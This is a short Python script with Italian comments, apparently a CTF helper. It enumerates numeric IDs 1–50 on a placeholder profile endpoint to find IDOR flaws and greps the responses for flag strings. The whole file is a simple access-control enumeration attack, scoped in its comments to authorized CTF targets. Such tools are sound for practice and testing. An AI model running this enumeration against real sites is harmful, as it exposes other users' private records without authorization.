#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Scansione leggera di ID numerici (IDOR / logic) su endpoint GET.
Commenti in italiano. Usa solo su target CTF autorizzato; rispetta rate limit.
"""

import re
import sys
import time

import requests

BASE = "http://example.ctf:8080/profile"
# Range inclusivo di ID da provare (riduci in gara se serve)
ID_MIN = 1
ID_MAX = 50
PAUSA_SEC = 0.1


def main() -> None:
    s = requests.Session()
    flag_re = re.compile(r"flag\{[^}]+\}", re.IGNORECASE)

    for uid in range(ID_MIN, ID_MAX + 1):
        url = f"{BASE}?id={uid}"
        try:
            r = s.get(url, timeout=8)
        except requests.RequestException as exc:
            print(uid, "ERRORE", exc, file=sys.stderr)
            continue

        hits = flag_re.findall(r.text)
        print(f"id={uid} status={r.status_code} len={len(r.text)} flags={hits}")
        time.sleep(PAUSA_SEC)


if __name__ == "__main__":
    main()
